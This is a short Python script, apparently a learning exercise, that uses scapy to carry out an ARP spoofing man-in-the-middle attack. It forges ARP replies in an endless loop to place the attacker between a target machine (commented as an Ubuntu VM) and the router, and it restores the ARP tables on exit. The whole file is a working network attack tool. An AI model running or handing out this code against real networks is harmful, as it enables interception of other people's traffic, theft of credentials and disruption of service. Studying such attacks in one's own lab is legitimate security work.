#!/usr/bin/env python

import scapy.all as scapy
import time
import sys

def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast/arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout=2, verbose=False)[0]
    
    if len(answered_list) == 0:
        print(f"[!] Could not find MAC for {ip}")
        return None
    return answered_list[0][1].hwsrc

def spoof(target_ip, spoof_ip, target_mac):
    # Properly construct the spoofed packet with Ethernet layer
    packet = scapy.Ether(dst=target_mac)/scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.sendp(packet, verbose=False)

def restore(destination_ip, source_ip, destination_mac, source_mac):
    packet = scapy.Ether(dst=destination_mac)/scapy.ARP(op=2, pdst=destination_ip, hwdst=destination_mac, 
                                                         psrc=source_ip, hwsrc=source_mac)
    scapy.sendp(packet, count=4, verbose=False)

target_ip = "192.168.1.64"   # Ubuntu VM
gateway_ip = "192.168.1.1"   # Router

try:
    # Get MAC addresses first
    print("[+] Getting MAC addresses...")
    target_mac = get_mac(target_ip)
    gateway_mac = get_mac(gateway_ip)
    
    if not target_mac or not gateway_mac:
        print("[!] Failed to get MAC addresses")
        sys.exit(1)
        
    print(f"[+] Target MAC: {target_mac}")
    print(f"[+] Gateway MAC: {gateway_mac}")
    print("[+] Starting ARP spoofing attack...")
    
    sent_packets_count = 0
    while True:
        # Tell target that we are the gateway
        spoof(target_ip, gateway_ip, target_mac)
        # Tell gateway that we are the target
        spoof(gateway_ip, target_ip, gateway_mac)
        
        sent_packets_count += 2
        print(f"\r[*] Packets sent: {sent_packets_count}", end="")
        sys.stdout.flush()
        time.sleep(2)
        
except KeyboardInterrupt:
    print("\n[!] Detected Ctrl+C... Restoring ARP tables...")
    restore(target_ip, gateway_ip, target_mac, gateway_mac)
    restore(gateway_ip, target_ip, gateway_mac, target_mac)
    print("[+] ARP tables restored")
